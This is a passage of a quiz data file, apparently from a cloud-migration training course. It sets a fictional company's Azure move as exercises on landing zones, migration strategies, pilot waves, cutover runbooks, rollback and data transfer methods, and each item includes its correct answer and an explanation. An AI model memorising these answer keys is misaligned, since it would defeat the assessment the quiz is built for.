          "Data | Size | Constraint\nOrders database (ORDERS-SQL) | 600 GB | Orders arrive all day; at most 30 minutes of downtime\nReporting database | 5 GB | A weekend window is fine\nScanned archive | 30 TB | Office internet link is 100 Mbps and shared",
      },
    ],
    parts: [
      {
        id: "landing",
        kind: "single",
        lesson: 1,
        prompt: "Hannah wants servers moving next week, but the landing zone does not exist yet. What do you tell her?",
        options: [
          { id: "a", label: "Build the landing zone (subscriptions, networking, identity, policy, logging) first, because the first server needs somewhere prepared to land." },
          { id: "b", label: "Start moving servers now and build the networking as they arrive." },
          { id: "c", label: "A landing zone is only needed for AWS, not Azure." },
          { id: "d", label: "Skip it: a migration tool creates everything the servers need." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: the landing zone is the prepared environment with networking, identity, policy and logging that workloads land in, and it is built before the first server moves. The driver is the 31 March lease end, but starting without a landing zone makes the first wave the test of everything at once.",
      },
      {
        id: "strategies",
        kind: "table",
        lesson: 2,
        prompt: "Choose a migration strategy for each of these workloads.",
        columns: ["Strategy"],
        rows: [
          { id: "wiki", label: "WIKI01 (nobody has signed in for 14 months)", cells: [{ id: "wiki", column: "Strategy" }] },
          { id: "mail", label: "MAIL01 (the vendor offers a hosted version)", cells: [{ id: "mail", column: "Strategy" }] },
          { id: "sql", label: "ORDERS-SQL (SQL Server 2014 out of support; move to a managed database)", cells: [{ id: "sql", column: "Strategy" }] },
          { id: "pay", label: "PAY01 (must stay on hardware we control)", cells: [{ id: "pay", column: "Strategy" }] },
          { id: "build", label: "BUILD01 (works fine, deadline is close)", cells: [{ id: "build", column: "Strategy" }] },
        ],
        options: [
          { id: "retire", label: "Retire" },
          { id: "repurchase", label: "Repurchase" },
          { id: "replatform", label: "Replatform" },
          { id: "retain", label: "Retain" },
          { id: "rehost", label: "Rehost" },
          { id: "refactor", label: "Refactor" },
        ],
        answer: { wiki: "retire", mail: "repurchase", sql: "replatform", pay: "retain", build: "rehost" },
        explanation:
          "Lesson 2: pick a strategy per workload. Retire what nobody uses, repurchase as software as a service where a hosted version exists, replatform to a managed database with small changes, retain what must stay, and rehost when the deadline matters. Refactoring everything means the migration never finishes.",
      },
      {
        id: "discovery",
        kind: "single",
        lesson: 3,
        prompt: "The discovery appliance ran for three days. What is the risk, and what do you do?",
        options: [
          { id: "a", label: "It will miss monthly peaks such as REPORT01's heavy report on the 1st, so let discovery run for several weeks before sizing." },
          { id: "b", label: "None: three days is enough to size any server." },
          { id: "c", label: "Size the cloud servers from the old hardware instead, which is safer." },
          { id: "d", label: "Nothing, because the application owners always know the exact sizes." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: performance history matters, so run discovery long enough to catch month-end or quarterly peaks, and size from measured use rather than from the old hardware. Confirm the assessment with the application owners as well.",
      },
      {
        id: "wave",
        kind: "multi",
        lesson: 4,
        prompt: "Choose the five servers for the pilot wave. Choose exactly the low-risk, independent ones.",
        options: [
          { id: "test", label: "TEST01" },
          { id: "build", label: "BUILD01" },
          { id: "docs", label: "DOCS01" },
          { id: "intra", label: "INTRA01" },
          { id: "report", label: "REPORT01" },
          { id: "app", label: "ORDERS-APP" },
          { id: "sql", label: "ORDERS-SQL" },
          { id: "mail", label: "MAIL01" },
          { id: "pay", label: "PAY01" },
          { id: "wiki", label: "WIKI01" },
        ],
        answer: ["test", "build", "docs", "intra", "report"],
        explanation:
          "Lesson 4: start with a pilot wave of low-risk, low-impact systems that prove the landing zone, the link, the tooling and the process. These five do not depend on anything else. The order system is business-critical and goes last, mail talks to everything, payroll is retained and the wiki is retired rather than moved.",
      },
      {
        id: "dependency",
        kind: "single",
        lesson: 3,
        prompt: "When the order system does move, how should ORDERS-APP and ORDERS-SQL be handled?",
        options: [
          { id: "a", label: "Together in the same wave, because they talk to each other and the dependency would break if split with no working link." },
          { id: "b", label: "ORDERS-APP in wave 1 and ORDERS-SQL in wave 4, to spread the risk." },
          { id: "c", label: "Move the database first and fix the application afterwards." },
          { id: "d", label: "Dependencies only matter for SQL servers on AWS." },
        ],
        answer: "a",
        explanation:
          "Lessons 3 and 4: dependency analysis shows which servers talk to which, and servers that depend on each other move together. Splitting them across waves puts the connection across the link between on-premises and the cloud, which must then work and perform well.",
      },
      {
        id: "runbook",
        kind: "order",
        lesson: 4,
        prompt: "Put the cutover for one server in order.",
        items: [
          { id: "validate", label: "Run the validation checks" },
          { id: "dns", label: "Update DNS and connection strings" },
          { id: "stop", label: "Stop the application on the source server" },
          { id: "ttl", label: "Lower the DNS TTL a day or two before the window" },
          { id: "announce", label: "Confirm backups and the last replication, then announce the start of the window" },
          { id: "final", label: "Run the final sync and start the cloud copy" },
          { id: "decide", label: "Decide go or roll back at the fixed decision point" },
        ],
        answer: ["ttl", "announce", "stop", "final", "dns", "validate", "decide"],
        explanation:
          "Lessons 4 and 5: lower the TTL ahead of time, confirm backups and replication, stop the source, run the final sync and start the cloud copy, switch DNS, validate, and decide at the agreed time. The source stays switched off but intact until sign-off.",
      },
      {
        id: "rollback",
        kind: "multi",
        lesson: 5,
        prompt: "Hannah wants to be able to go back. Which parts of the plan make that possible? Choose all that apply.",
        options: [
          { id: "keep", label: "Keep the source server switched off but intact for an agreed period after cutover" },
          { id: "decision", label: "Set a decision point: if validation has not passed by then, roll back" },
          { id: "accept", label: "Agree measurable acceptance checks with each application owner before the cutover" },
          { id: "copyback", label: "Plan how data written in the cloud would be copied back before the cutover starts" },
          { id: "delete", label: "Delete the source straight after cutover to avoid confusion" },
          { id: "running", label: "Call it a success once the VM is running" },
        ],
        answer: ["keep", "decision", "accept", "copyback"],
        explanation:
          "Lesson 5: rollback only works while the source is intact and data has not diverged, so keep it until sign-off, set a decision point, validate against agreed checks and plan the data copy-back. A running VM is not the same as a working application, and deleting the source removes the way back.",
      },
      {
        id: "data",
        kind: "table",
        lesson: 6,
        prompt: "Choose a method for each piece of data.",
        columns: ["Method"],
        rows: [
          { id: "orders", label: "Orders database, 600 GB, at most 30 minutes of downtime", cells: [{ id: "orders", column: "Method" }] },
          { id: "reporting", label: "Reporting database, 5 GB, a weekend window is fine", cells: [{ id: "reporting", column: "Method" }] },
          { id: "archive", label: "Scanned archive, 30 TB, shared 100 Mbps link", cells: [{ id: "archive", column: "Method" }] },
        ],
        options: [
          { id: "online", label: "Online migration with continuous replication (for example Azure Database Migration Service)" },
          { id: "offline", label: "Offline backup and restore in the downtime window" },
          { id: "device", label: "Ship a physical device (Azure Data Box), then sync the changes" },
          { id: "network", label: "Copy everything over the office link and hope" },
        ],
        answer: { orders: "online", reporting: "offline", archive: "device" },
        explanation:
          "Lesson 6: data size and the downtime you can accept decide the method. A large, busy database with minutes of downtime needs an online migration (watch the replication lag before cutover), a small database with a window is simplest as an offline restore, and tens of terabytes over a slow shared link is faster on a shipped device followed by an online sync. 30 TB over 100 Mbps at full speed takes about four weeks, and the real link is slower.",
      },
    ],
  },
];
